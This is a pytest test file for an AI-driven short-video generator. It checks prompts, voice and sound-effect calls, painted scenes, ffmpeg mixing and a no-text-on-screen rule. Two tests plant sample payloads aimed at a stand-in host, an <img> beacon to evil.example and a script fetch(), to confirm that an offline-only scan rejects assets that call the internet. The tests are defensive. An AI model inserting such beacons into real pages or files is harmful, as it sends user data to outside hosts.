def test_the_named_length_reaches_the_prompt(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    make("Mach mir ein kurzes 30-Sekunden-Horror-Video", tmp_path / "videos", run=fake, skill=skill)
    assert "30–30 seconds" in fake.calls[1][1]


def test_captions_stay_free_in_the_prompt(tmp_path: Path, skill: Path) -> None:
    """6.27 live 11.11.: the astronaut walked over the captions in parts 2 and 3."""
    fake = Fake()
    make("Ein Video über Haie", tmp_path / "videos", run=fake, skill=skill)
    prompt = fake.calls[1][1]
    assert "NO TEXT ON SCREEN" in prompt and "ENGLISH" in prompt and "English voice-over" in prompt


def test_a_voice_longer_than_the_picture_holds_the_last_frame(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Live 11.11.: part 1's voice ran 27.5 s on a 26 s picture — the last sentence was cut."""
    monkeypatch.setattr(video_gen, "speak", lambda text, out, go, voice="": out.write_bytes(b"mp3"))
    lengths = {"voice.mp3": 27.5, "out.mp4": 26.0}
    monkeypatch.setattr(video_gen, "media_seconds", lambda path, *rest: lengths.get(Path(path).name))
    fake = Fake()
    fake.narration = "Ein langer Satz."
    make("Mars", tmp_path / "videos", run=fake, skill=skill)
    mux = next(argv for argv, _, _ in fake.calls if "-filter_complex" in argv)
    graph = mux[mux.index("-filter_complex") + 1]
    assert "tpad=stop_mode=clone:stop_duration=2.30" in graph and mux[mux.index("-c:v") + 1] == "libx264"
    lengths["voice.mp3"] = 20.0  # a short voice: the picture is copied untouched
    fake2 = Fake()
    fake2.narration = "Kurz."
    make("Mars", tmp_path / "videos2", run=fake2, skill=skill)
    mux2 = next(argv for argv, _, _ in fake2.calls if "-filter_complex" in argv)
    assert mux2[mux2.index("-c:v") + 1] == "copy"


def test_claude_picks_a_known_voice_else_george(tmp_path: Path) -> None:
    assert video_gen.chosen_voice(tmp_path) == "George"  # no voice.txt
    (tmp_path / "voice.txt").write_text("callum\n", "utf-8")
    assert video_gen.chosen_voice(tmp_path) == "Callum"
    (tmp_path / "voice.txt").write_text("Morgan Freeman", "utf-8")  # not in the list
    assert video_gen.chosen_voice(tmp_path) == "George"
    assert "voice.txt" in video_gen.VOICE_RULE and "Callum" in video_gen.VOICE_RULE


def test_elevenlabs_speaks_with_the_chosen_voice_and_edge_only_steps_in(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    used: list[str] = []
    monkeypatch.setattr(video_gen, "eleven_ready", lambda: "key")
    monkeypatch.setattr(video_gen, "speak_eleven", lambda text, out, voice, key, go: used.append(voice))
    monkeypatch.setattr(video_gen, "speak_edge", lambda text, out, go: used.append("edge"))
    video_gen.speak("Hallo", tmp_path / "v.mp3", lambda: True, "Callum")
    assert used == ["Callum"]

    def down(text: str, out: Path, voice: str, key: str, go: Any) -> None:
        raise ConnectionError("quota")

    monkeypatch.setattr(video_gen, "speak_eleven", down)
    video_gen.speak("Hallo", tmp_path / "v.mp3", lambda: True, "Callum")
    assert used == ["Callum", "edge"]
    monkeypatch.setattr(video_gen, "eleven_ready", lambda: None)  # no key / not allowed
    video_gen.speak("Hallo", tmp_path / "v.mp3", lambda: True, "Callum")
    assert used == ["Callum", "edge", "edge"]


def test_a_series_keeps_one_voice_and_later_parts_recap(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    seen: list[tuple[str | None, str]] = []

    def fake_make(wish: str, target: Path, go: Any, **kw: Any) -> Path:
        seen.append((kw.get("voice"), kw["brief"]))
        out = target / kw["name"]
        out.parent.mkdir(parents=True, exist_ok=True)
        out.write_bytes(b"mp4")
        return out

    monkeypatch.setattr(video_gen, "make", fake_make)
    make_series("Horror", 3, tmp_path / "videos", run=SeriesFake({**PLAN, "voice": "Callum"}), skill=skill)
    assert [voice for voice, _ in seen] == ["Callum"] * 3
    assert "recaps" not in seen[0][1] and all("recaps" in brief for _, brief in seen[1:])
    seen.clear()
    make_series("Horror", 3, tmp_path / "v2", run=SeriesFake({**PLAN, "voice": "Unbekannt"}), skill=skill)
    assert [voice for voice, _ in seen] == ["George"] * 3


def test_a_stop_before_the_request_sends_nothing(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import urllib.request

    sent: list[object] = []
    monkeypatch.setattr(urllib.request, "urlopen", lambda *a, **k: sent.append(a))
    with pytest.raises(VideoError, match="Abgebrochen"):
        video_gen.speak_eleven("Hallo", tmp_path / "v.mp3", "Callum", "key", lambda: False)
    assert sent == [] and not (tmp_path / "v.mp3").exists()


def test_the_key_and_error_text_never_reach_the_log(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from loguru import logger

    lines: list[str] = []
    sink = logger.add(lines.append, level="DEBUG")
    try:
        monkeypatch.setattr(video_gen, "eleven_ready", lambda: "SENTINEL_KEY_4711")

        def leaky(text: str, out: Path, voice: str, key: str, go: Any) -> None:
            raise ConnectionError(f"401 for {key}")

        monkeypatch.setattr(video_gen, "speak_eleven", leaky)
        monkeypatch.setattr(video_gen, "speak_edge", lambda text, out, go: None)
        video_gen.speak("Hallo", tmp_path / "v.mp3", lambda: True, "Callum")
    finally:
        logger.remove(sink)
    assert lines and not any("SENTINEL_KEY_4711" in line for line in lines)


def test_elevenlabs_needs_a_key_and_the_provider_entry(monkeypatch: pytest.MonkeyPatch) -> None:
    from ace_desktop import keys

    monkeypatch.setattr(keys, "get", lambda name: None)
    assert video_gen.eleven_ready() is None
    monkeypatch.setattr(keys, "get", lambda name: "k" if name == "ELEVENLABS_API_KEY" else None)
    assert video_gen.eleven_ready() == "k"  # config/providers.yaml allows elevenlabs_tts for public text
    import ace_kernel.config as config

    def broken(path: Path) -> object:
        raise ValueError("kaputt")

    monkeypatch.setattr(config, "load_providers", broken)
    assert video_gen.eleven_ready() is None  # fail-closed
    monkeypatch.undo()
    monkeypatch.setattr(keys, "get", lambda name: "k")
    from ace_kernel.router import Router

    monkeypatch.setattr(Router, "allowed", lambda self, provider, data_class: False)
    assert video_gen.eleven_ready() is None  # providers.yaml says no → no ElevenLabs


SCENE_PLAN = {
    "look": "Dark painterly night, Jonas (40, beard, dark jacket)",
    "scenes": ["House", "Door", "Car"],
}


class ScenesFake(Fake):
    """The scene planning call (no tools) answers with ``SCENE_PLAN``; everything else like ``Fake``."""

    def __call__(self, argv: list[str], stdin: str, cwd: Path, timeout: float, go: Any) -> tuple[int, str]:
        if argv[0] == "claude" and argv[argv.index("--tools") + 1] == "":
            self.calls.append((argv, stdin, cwd))
            return 0, json.dumps({"result": json.dumps(SCENE_PLAN)})
        return super().__call__(argv, stdin, cwd, timeout, go)


def _painter(monkeypatch: pytest.MonkeyPatch, fail_at: int = 0) -> list[str]:
    """ChatGPT's image tool, faked: a PNG with C2PA-like URLs in its bytes (live 12.11.: 6 hits)."""
    from ace_desktop import image_gen

    asked: list[str] = []

    def generate(wish: str, target: Path, go: Any = None, **kw: Any) -> Path:
        asked.append(wish)
        if fail_at and len(asked) >= fail_at:
            raise image_gen.ImageError("Limit erreicht")
        target.mkdir(parents=True, exist_ok=True)
        out = target / f"img_{len(asked)}.png"
        out.write_bytes(video_gen.PNG_MAGIC + b" c2pa https://c2pa.org/manifest " + bytes([len(asked)]))
        return out

    monkeypatch.setattr(image_gen, "generate", generate)
    return asked


@pytest.mark.painted
def test_chatgpt_paints_every_planned_scene_and_claude_animates_them(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    asked = _painter(monkeypatch)
    fake = ScenesFake()
    out = make("Horror im Haus", tmp_path / "videos", run=fake, skill=skill)
    assert out.is_file()  # rendered: the painted PNGs' URLs did not stop the offline check
    film = out.parent / "film"
    names = sorted(p.name for p in (film / "assets").iterdir())
    assert names == ["scene_01.png", "scene_02.png", "scene_03.png"]
    assert not (film / "painted").exists()  # ChatGPT's raw files stay outside the project
    assert all("Jonas (40, beard, dark jacket)" in wish and "no text" in wish for wish in asked)
    main = next(stdin for argv, stdin, _ in fake.calls if argv[0] == "claude" and "--allowedTools" in argv)
    assert "assets/scene_01.png, assets/scene_02.png, assets/scene_03.png" in main
    assert "Never draw people" in main


@pytest.mark.painted
def test_a_changed_painted_file_is_scanned_again(tmp_path: Path) -> None:
    """Only the exact bytes Ace painted are trusted: the model rewriting one still meets the URL check."""
    import hashlib

    project = tmp_path / "film"
    (project / "assets").mkdir(parents=True)
    image = project / "assets" / "scene_01.png"
    image.write_bytes(b"\x89PNG https://c2pa.org/x")
    painted = {image: hashlib.sha256(image.read_bytes()).hexdigest()}
    video_gen.offline_only(project, {}, lambda: None, painted)  # trusted as painted
    image.write_bytes(b"<img src='https://evil.example/leak'>")
    with pytest.raises(VideoError, match="Internet-Adressen"):
        video_gen.offline_only(project, {}, lambda: None, painted)


@pytest.mark.painted
def test_a_failing_painter_keeps_what_is_painted_and_none_means_drawn(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    _painter(monkeypatch, fail_at=3)  # the third image fails (limit)
    out = make("Horror", tmp_path / "videos", run=ScenesFake(), skill=skill)
    names = sorted(p.name for p in (out.parent / "film" / "assets").iterdir())
    assert names == ["scene_01.png", "scene_02.png"]
    _painter(monkeypatch, fail_at=1)  # nothing painted: the video is drawn as before
    fake = ScenesFake()
    out2 = make("Horror", tmp_path / "videos2", run=fake, skill=skill)
    assert out2.is_file() and not (out2.parent / "film" / "assets").exists()
    main = next(stdin for argv, stdin, _ in fake.calls if argv[0] == "claude" and "--allowedTools" in argv)
    assert "already painted" not in main


@pytest.mark.painted
def test_a_stop_while_painting_is_a_stop(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from ace_desktop import image_gen

    state = {"go": True}

    def stopped(wish: str, target: Path, go: Any = None, **kw: Any) -> Path:
        state["go"] = False
        raise image_gen.ImageError("Abgebrochen.")

    monkeypatch.setattr(image_gen, "generate", stopped)
    with pytest.raises(VideoError, match="Abgebrochen"):
        make("Horror", tmp_path / "videos", lambda: state["go"], run=ScenesFake(), skill=skill)
    assert not list((tmp_path / "videos").rglob("clip_*.mp4"))


@pytest.mark.painted
def test_a_stop_right_after_painting_writes_nothing(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Codex 12.11.: an image that finishes during a stop is never copied into the project."""
    from ace_desktop import image_gen

    state = {"go": True}

    def finishes_late(wish: str, target: Path, go: Any = None, **kw: Any) -> Path:
        target.mkdir(parents=True, exist_ok=True)
        out = target / "late.png"
        out.write_bytes(video_gen.PNG_MAGIC + b"x")
        state["go"] = False
        return out

    monkeypatch.setattr(image_gen, "generate", finishes_late)
    with pytest.raises(VideoError, match="Abgebrochen"):
        make("Horror", tmp_path / "videos", lambda: state["go"], run=ScenesFake(), skill=skill)
    assert not list((tmp_path / "videos").rglob("scene_*.png"))


@pytest.mark.painted
@pytest.mark.parametrize(
    "plan",
    [{"look": None, "scenes": "ABC"}, {"look": "x", "scenes": ["a"]}, {"look": "x", "scenes": ["a", 2, "c"]}],
)
def test_a_sloppy_scene_plan_paints_nothing(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch, plan: Any
) -> None:
    asked = _painter(monkeypatch)
    monkeypatch.setattr(sys.modules[__name__], "SCENE_PLAN", plan)
    out = make("Horror", tmp_path / "videos", run=ScenesFake(), skill=skill)
    assert out.is_file() and asked == []  # drawn as before


@pytest.mark.painted
def test_only_a_real_png_is_trusted(tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from ace_desktop import image_gen

    def html(wish: str, target: Path, go: Any = None, **kw: Any) -> Path:
        target.mkdir(parents=True, exist_ok=True)
        out = target / "fake.png"
        out.write_bytes(b"<script>fetch('https://evil.example')</script>")
        return out

    monkeypatch.setattr(image_gen, "generate", html)
    out = make("Horror", tmp_path / "videos", run=ScenesFake(), skill=skill)
    assert not (out.parent / "film" / "assets").exists()  # not a PNG: never placed, the video is drawn


@pytest.mark.painted
@pytest.mark.parametrize(
    "answer", [json.dumps({"result": ['{"look": "x", "scenes": ["a", "b"]}']}), "{" * 5000]
)
def test_a_strange_planner_answer_never_costs_the_video(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch, answer: str
) -> None:
    """Codex r2: a non-string ``result`` is no plan; deep nesting is no crash."""
    asked = _painter(monkeypatch)

    class Odd(Fake):
        def __call__(
            self, argv: list[str], stdin: str, cwd: Path, timeout: float, go: Any
        ) -> tuple[int, str]:
            if argv[0] == "claude" and argv[argv.index("--tools") + 1] == "":
                return 0, answer
            return super().__call__(argv, stdin, cwd, timeout, go)

    assert make("Horror", tmp_path / "videos", run=Odd(), skill=skill).is_file() and asked == []


def test_real_motion_is_the_default_never_a_slideshow(tmp_path: Path, skill: Path) -> None:
    """Noah 12.11.: 'really videos — stickmen are fine'; ~80 s; a hard two-option dilemma at the end."""
    assert video_gen.PAINTED_SCENES is False
    assert (video_gen.MIN_S, video_gen.MAX_S) == (40, 90)
    fake = Fake()
    make("A man finds a wallet", tmp_path / "videos", run=fake, skill=skill)
    prompt = fake.calls[1][1]
    assert "rigged 2D vector characters" in prompt and "walk and run cycles" in prompt
    assert (
        "40–90 seconds" in prompt
        and "the length THIS story" in prompt
        and "two options" in prompt
        and "choices.txt" in prompt
    )


def test_text_on_screen_gets_the_repair_round_and_is_never_rendered_if_it_stays(
    tmp_path: Path, skill: Path
) -> None:
    """Noah 12.11.: no text on screen — checked in code, not only asked for (Codex 12.11.)."""
    fake = Fake()
    fake.html = "<html><head><title>ok</title><style>p{}</style></head>"  # head/title/style are not on screen
    page = "<body><svg><text>THE WALLET</text></svg><!-- zzhidden --><script>let a='x'</script></body></html>"
    fake.on_claude = lambda: (fake.calls[-1][2] / "index.html").write_text(fake.html + page, "utf-8")
    with pytest.raises(VideoError, match="noch Fehler"):
        make("A man finds a wallet", tmp_path / "videos", run=fake, skill=skill)
    assert fake.kinds() == ["init", "claude", "lint", "claude", "lint"]
    assert (
        "THE WALLET" in fake.calls[3][1]
        and "'x'" not in fake.calls[3][1]
        and "zzhidden" not in fake.calls[3][1]
    )


def test_valid_choices_land_next_to_the_video_and_bad_ones_are_dropped(tmp_path: Path, skill: Path) -> None:
    """Noah 12.11.: the dilemma's A/B for the later comment vote — exactly two short lines."""
    for text, kept in [("Keep the money\n\n  Return   it \n", ["Keep the money", "Return it"]),
                       ("only one", None), ("a\nb\nc", None)]:  # fmt: skip
        fake = Fake()
        fake.on_claude = lambda text=text, fake=fake: (fake.calls[-1][2] / "choices.txt").write_text(
            text, "utf-8"
        )
        out = make("A man finds a wallet", tmp_path / "videos", run=fake, skill=skill)
        side = out.with_suffix(".choices.txt")
        assert (side.read_text("utf-8").splitlines() if side.exists() else None) == kept


def test_never_rendered_containers_are_not_text_on_screen(tmp_path: Path) -> None:
    """Codex r2: <template>/<noscript> never show; <defs> text does (via <use>) and stays checked."""
    page = tmp_path / "index.html"
    page.write_text("<body><template>A</template><noscript>B</noscript>&nbsp;</body>", "utf-8")
    assert video_gen.screen_text(tmp_path) == []
    page.write_text("<svg><defs><text id='t'>C</text></defs><use href='#t'/></svg>", "utf-8")
    assert "'C'" in str(video_gen.screen_text(tmp_path))


def test_a_picture_much_longer_than_the_voice_is_cut_after_the_last_word(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Live 12.11.: the voice ended at 49.9 s / 64.5 s of an 80 s video — no silent stretch after it."""
    monkeypatch.setattr(video_gen, "speak", lambda text, out, go, voice="": out.write_bytes(b"mp3"))
    lengths = {"voice.mp3": 64.5, "out.mp4": 80.0}
    monkeypatch.setattr(video_gen, "media_seconds", lambda path, *rest: lengths.get(Path(path).name))
    fake = Fake()
    fake.narration = "Who should she save?"
    make("Fire", tmp_path / "videos", run=fake, skill=skill)
    mux = next(argv for argv, _, _ in fake.calls if "-filter_complex" in argv)
    assert mux[mux.index("-t") + 1] == "67.00" and mux[mux.index("-c:v") + 1] == "copy"
    lengths["voice.mp3"] = 78.0  # within the ending's room: nothing is cut
    fake2 = Fake()
    fake2.narration = "Who should she save?"
    make("Fire", tmp_path / "videos2", run=fake2, skill=skill)
    assert "-t" not in next(argv for argv, _, _ in fake2.calls if "-filter_complex" in argv)


def test_a_short_video_never_asks_for_more_words_than_it_allows(tmp_path: Path, skill: Path) -> None:
    """Codex r3: 30 s asked for at least 75 and at most 71 words."""
    fake = Fake()
    make("A 30 second video about a lost dog", tmp_path / "videos", run=fake, skill=skill)
    assert "at least 71 and at most 71 words" in fake.calls[1][1]


def test_the_sound_plan_is_bounded_and_drops_what_is_malformed(tmp_path: Path) -> None:
    cues = [{"at": 0, "sound": "deep impact", "seconds": 2}, {"at": 5, "sound": "alarm", "seconds": 99},
            {"at": 90, "sound": "after the end", "seconds": 1}, {"at": "3", "sound": "x", "seconds": 1},
            {"at": 4, "sound": "  ", "seconds": 1}, "junk"]  # fmt: skip
    cues += [{"at": 10 + i, "sound": f"step {i}", "seconds": 0.1} for i in range(20)]
    (tmp_path / "sfx.json").write_text(json.dumps({"ambience": "wind", "cues": cues}), "utf-8")
    ambience, plan = video_gen.sound_plan(tmp_path, 80.0)
    assert ambience == "wind" and len(plan) == video_gen.MAX_CUES
    assert plan[:3] == [(0.0, "deep impact", 2.0), (5.0, "alarm", 8.0), (10.0, "step 0", 0.5)]
    (tmp_path / "sfx.json").write_text("not json", "utf-8")
    assert video_gen.sound_plan(tmp_path, 80.0) == ("", [])


def test_the_mix_loops_the_ambience_and_places_each_cue_at_its_second(tmp_path: Path) -> None:
    more, graph = video_gen.audio_mix([(tmp_path / "amb.mp3", None), (tmp_path / "alarm.mp3", 12.5)])
    assert more == ["-stream_loop", "-1", "-i", str(tmp_path / "amb.mp3"), "-i", str(tmp_path / "alarm.mp3")]
    assert "[1:a]apad,asplit=2[vo][key]" in graph and "[2:a]loudnorm=I=-33" in graph
    assert "loudnorm=I=-25,aresample=44100,adelay=12500:all=1[s3]" in graph  # every sound equally loud
    assert "[s2][s3]amix=inputs=2" in graph and "[fx][key]sidechaincompress" in graph  # ducked
    assert graph.endswith(f"[vo][duck]amix=inputs=2:duration=first:normalize=0,{video_gen.MASTER}[a]")
    assert video_gen.audio_mix([]) == ([], f"[1:a]apad,{video_gen.MASTER}[a]")  # the voice alone, mastered


def test_planned_sounds_are_made_and_mixed_under_the_voice(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Noah 12.11.: 'an alarm sound when the alarm goes off' — ElevenLabs makes it, ffmpeg puts it there."""
    monkeypatch.setattr(video_gen, "speak", lambda text, out, go, voice="": out.write_bytes(b"mp3"))
    monkeypatch.setattr(
        video_gen, "media_seconds", lambda path, *rest: {"voice.mp3": 76.0}.get(Path(path).name, 80.0)
    )
    monkeypatch.setattr(video_gen, "eleven_ready", lambda: "key")
    asked: list[dict[str, object]] = []

    def post(path: str, body: dict[str, object], key: str, go: object, timeout: float) -> bytes:
        asked.append(body)
        if body["text"] == "broken":
            raise ConnectionError("ElevenLabs: HTTPError")  # one failed sound is left out
        return b"sfx"

    monkeypatch.setattr(video_gen, "eleven_post", post)
    plan = {"ambience": "hospital hum", "cues": [{"at": 12.5, "sound": "fire alarm bell", "seconds": 3},
                                               {"at": 15, "sound": "broken", "seconds": 1}]}  # fmt: skip
    fake = Fake()
    fake.narration = "In ten minutes, she must choose."
    fake.on_claude = lambda: (fake.calls[-1][2] / "sfx.json").write_text(json.dumps(plan), "utf-8")
    make("A firefighter", tmp_path / "videos", run=fake, skill=skill)
    assert [(b["text"], b["loop"], b["model_id"]) for b in asked] == [
        ("hospital hum", True, video_gen.SFX_MODEL), ("fire alarm bell", False, video_gen.SFX_MODEL),
        ("broken", False, video_gen.SFX_MODEL)]  # fmt: skip
    mux = next(argv for argv, _, _ in fake.calls if "-filter_complex" in argv)
    graph = mux[mux.index("-filter_complex") + 1]
    assert "-stream_loop" in mux and "adelay=12500" in graph and "[s2][s3]amix=inputs=2" in graph
    assert "-shortest" in mux  # the looped ambience never outlasts the picture


def test_a_stop_while_a_sound_is_made_stays_a_stop(
    tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(video_gen, "eleven_ready", lambda: "key")

    def post(*args: object) -> bytes:
        raise VideoError("Abgebrochen.")

    monkeypatch.setattr(video_gen, "eleven_post", post)
    fake = Fake()
    fake.on_claude = lambda: (fake.calls[-1][2] / "sfx.json").write_text('{"ambience": "wind"}', "utf-8")
    with pytest.raises(VideoError, match="Abgebrochen"):
        make("A firefighter", tmp_path / "videos", run=fake, skill=skill)
    assert not list((tmp_path / "videos").rglob("clip_*.mp4"))


def test_the_ab_end_card_is_the_only_text_allowed_on_screen(tmp_path: Path) -> None:
    (tmp_path / "choices.txt").write_text("Save Nina\nStay for Theo\n", "utf-8")
    card = '<div id="ace-choices"><p>A: Save Nina</p><p>B: Stay for Theo</p></div>'
    page = tmp_path / "index.html"
    page.write_text(f"<body><svg><g/></svg>{card}</body>", "utf-8")
    assert video_gen.screen_text(tmp_path) == []
    page.write_text(f"<body>{card}<h1>Title</h1></body>", "utf-8")
    assert "Title" in str(video_gen.screen_text(tmp_path))
    (tmp_path / "choices.txt").unlink()  # no valid choices: the card is text like any other
    page.write_text(f"<body>{card}</body>", "utf-8")
    assert video_gen.screen_text(tmp_path)


def test_the_prompt_asks_for_a_hook_real_world_logic_sounds_and_the_end_card(
    tmp_path: Path, skill: Path
) -> None:
    fake = Fake()
    make("A horror story in an old hospital", tmp_path / "videos", run=fake, skill=skill)
    prompt = fake.calls[1][1]
    assert "THE HOOK" in prompt and "within 1.5 s" in prompt and "[Name]" in prompt and "ONE SCALE" in prompt
    assert "REAL-WORLD LOGIC" in prompt and "never on highways" in prompt
    assert "sfx.json" in prompt and "fire alarm" in prompt and 'id="ace-choices"' in prompt


def test_noahs_feedback_of_15_11_reaches_the_writing_the_stills_and_the_story_check(
    tmp_path: Path, skill: Path
) -> None:
    """Noah 15.11. on the two-moms video: the creature only clung to the wall in the hook, the phone was good
    but short, bad hands, the second hand turned beside the clock again, weird doors, the moms ignored each
    other — each became a rule in the prompt AND in the stills check (REAL) or the story editor."""
    fake = Fake()
    fake.stills = True
    make("A girl hears two moms", tmp_path / "videos", run=fake, skill=skill)
    prompt, look = fake.calls[1][1], fake.calls[4][1]
    assert "never a creature just clinging motionless" in prompt
    assert "cut for 3–5 s" in prompt and "1.5–3 s to a close-up of the phone" not in prompt
    assert "VOICES IN EARSHOT ANSWER EACH OTHER" in prompt and "that's not me" in prompt
    for text in (prompt, look):  # REAL goes into both
        assert "CLOCKS NEVER MOVE" in text and "never animate any part of a clock" in text
        assert "DOORS NEVER MOVE" in text and "door leaf swinging" not in text
        assert "doors turn on their hinges" not in text and "doors open into rooms" not in text
        assert "HANDS (" in text and "no close-ups that are about the hand" in text
        assert "a phone close-up is about the screen" in text  # Codex: the phone still sits in a hand
    # Codex: no older rule may undo them — „nothing ever stands still“, „doors open“, the 1.5–3 s cuts
    assert "nothing ever stands still" not in prompt and "(doors open," not in prompt
    assert "Clocks and doors are the exception" in prompt
    assert prompt.count("a phone moment holds 3–5 s") == 2  # both pace rules (PACE + THE VIRAL LOOK)
    assert "6) Characters who could hear each other" in video_gen.STORY_CHECK


def test_a_refused_sound_key_stops_asking_and_tells_noah(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Live 12.11.: Noah's key lacks sound_generation (401) — no 15 refused requests, health.py says it."""
    from ace_desktop import health

    monkeypatch.setattr(video_gen, "SOUNDS_REFUSED", set())
    monkeypatch.setattr(video_gen, "eleven_ready", lambda: "key")
    asked: list[object] = []

    def post(path: str, body: dict[str, object], *rest: object) -> bytes:
        asked.append(body["text"])
        raise ConnectionError("ElevenLabs: HTTP 401")

    monkeypatch.setattr(video_gen, "eleven_post", post)
    plan = {"ambience": "wind", "cues": [{"at": 1, "sound": "door", "seconds": 1}]}
    (tmp_path / "sfx.json").write_text(json.dumps(plan), "utf-8")
    assert video_gen.make_sounds(tmp_path, 80.0, lambda: True) == [] and asked == ["wind"]
    assert "Sound Effects" in (health.sounds_refused() or "")
    monkeypatch.setattr(video_gen, "eleven_post", lambda *args: b"sfx")
    assert len(video_gen.make_sounds(tmp_path, 80.0, lambda: True)) == 2 and health.sounds_refused() is None


def test_nan_infinite_and_boolean_cue_numbers_are_dropped(tmp_path: Path) -> None:
    """Codex r4: NaN survived the clamp and went to the paid API as non-standard JSON."""
    cues = '[{"at": NaN, "sound": "a", "seconds": 1}, {"at": 1, "sound": "b", "seconds": Infinity}, ' \
           '{"at": true, "sound": "c", "seconds": 1}, {"at": 2, "sound": "d", "seconds": 1}]'  # fmt: skip
    huge = ', {"at": 3, "sound": "e", "seconds": 1' + "9" * 400 + "}"  # Codex r5: no OverflowError
    (tmp_path / "sfx.json").write_text('{"cues": ' + cues[:-1] + huge + "]}", "utf-8")
    assert video_gen.sound_plan(tmp_path, 80.0) == ("", [(2.0, "d", 1.0)])


def test_the_ab_allowance_needs_the_card_and_passes_each_option_once(tmp_path: Path) -> None:
    """Codex r4: the options (or bare A/B/or) must not pass as a title anywhere else."""
    (tmp_path / "choices.txt").write_text("Save Nina\nStay for Theo\n", "utf-8")
    page = tmp_path / "index.html"
    page.write_text("<body><h1>Save Nina</h1><p>Stay for Theo</p></body>", "utf-8")  # no card element
    assert video_gen.screen_text(tmp_path)
    card = '<div id="ace-choices">A: Save Nina B: Stay for Theo</div>'
    page.write_text(f"<body><h1>Save Nina</h1>{card}</body>", "utf-8")  # an option twice: once is a title
    assert video_gen.screen_text(tmp_path)
    (tmp_path / "choices.txt").unlink()
    page.write_text("<body><p>A or B</p></body>", "utf-8")  # labels alone are text without a card
    assert video_gen.screen_text(tmp_path)


@pytest.mark.skipif(video_gen.shutil.which("ffmpeg") is None, reason="needs ffmpeg")
def test_real_ffmpeg_a_broken_sound_never_costs_the_voice_and_the_loop_ends(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Codex r4: a corrupt optional sound made the only mux fail → the video lost its voice too."""
    import subprocess

    def real(argv: list[str], stdin: str, cwd: Path, timeout: float, go: object) -> tuple[int, str]:
        done = subprocess.run(argv, capture_output=True, text=True, timeout=timeout, cwd=cwd, check=False)
        return done.returncode, done.stdout

    def lavfi(spec: str, out: Path, *args: str) -> Path:
        subprocess.run(
            ["ffmpeg", "-v", "error", "-y", "-f", "lavfi", "-i", spec, *args, str(out)], check=True
        )
        return out

    video = lavfi("color=c=black:s=64x64:d=2", tmp_path / "out.mp4", "-pix_fmt", "yuv420p")
    voice = lavfi("sine=f=300:d=3", tmp_path / "v.mp3")
    monkeypatch.setattr(video_gen, "speak", lambda text, out, go, v="": out.write_bytes(voice.read_bytes()))
    ambience = lavfi("anoisesrc=d=1:a=0.1", tmp_path / "amb.mp3")
    broken = tmp_path / "broken.mp3"
    broken.write_bytes(b"not an mp3" * 200)
    out = video_gen.with_voice(video, "Hello.", real, lambda: True, lambda: None,
                               sounds=[(ambience, None), (broken, 0.5)])  # fmt: skip
    assert out.name == "out_ton.mp4"  # the voice is there, mixed again without the sounds
    assert 3.5 <= (video_gen.media_seconds(out) or 0) <= 4.5  # picture held for the voice, nothing endless
    out.unlink()
    out = video_gen.with_voice(video, "Hello.", real, lambda: True, lambda: None, sounds=[(ambience, None)])
    assert out.name == "out_ton.mp4" and 3.5 <= (video_gen.media_seconds(out) or 0) <= 4.5  # loop ends


def test_the_master_is_as_loud_as_the_feed() -> None:
    """Research 13.11.: Shorts/TikTok/Reels play at about -14 LUFS; ours were ~-22 dB."""
    assert video_gen.MASTER.startswith("loudnorm=I=-14:TP=-1.5")


def test_an_instrumental_score_is_made_for_the_whole_video_and_mixed_lower_than_cues(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Noah 13.11.: 'vielleicht auch passende Musik' — ElevenLabs Music, instrumental, the video's length."""
    from ace_desktop import health

    monkeypatch.setattr(video_gen, "SOUNDS_REFUSED", set())
    monkeypatch.setattr(video_gen, "eleven_ready", lambda: "key")
    asked: list[tuple[str, dict[str, object]]] = []

    def post(path: str, body: dict[str, object], *rest: object) -> bytes:
        asked.append((path, body))
        return b"audio"

    monkeypatch.setattr(video_gen, "eleven_post", post)
    plan = {"music": "slow dark strings", "cues": [{"at": 1, "sound": "door", "seconds": 1}]}
    (tmp_path / "sfx.json").write_text(json.dumps(plan), "utf-8")
    made = video_gen.make_sounds(tmp_path, 80.5, lambda: True)
    assert asked[0] == (
        "music",
        {"prompt": "slow dark strings", "music_length_ms": 80500, "force_instrumental": True},
    )
    assert made[0] == (tmp_path / "music.mp3", 0.0) and len(made) == 2
    _, graph = video_gen.audio_mix(made)
    assert "[2:a]loudnorm=I=-24" in graph and "[3:a]loudnorm=I=-25" in graph  # cues under the music now

    def refused(path: str, body: dict[str, object], *rest: object) -> bytes:
        if path == "music":
            raise ConnectionError("ElevenLabs: HTTP 401")
        return b"audio"

    monkeypatch.setattr(video_gen, "eleven_post", refused)
    made = video_gen.make_sounds(tmp_path, 80.5, lambda: True)
    assert [p.name for p, _ in made] == ["sfx_00.mp3"]  # the sounds still come
    assert "Music" in (health.sounds_refused() or "")


def test_characters_speak_in_their_own_voice_the_rest_is_the_narrator() -> None:
    text = 'Mia froze. [Lily] "Who is there?" A voice answered. [creature] "Let me in." [Zorg] "Hi." [x] Run.'
    assert video_gen.cast_parts(text, "Callum") == [
        ("Callum", "Mia froze."),
        ("Lily", "Who is there?"),
        ("Callum", "A voice answered."),
        ("Creature", "Let me in."),
        ("Callum", "Hi. Run."),  # an unknown name: the narrator; a stray tag is never spoken
    ]
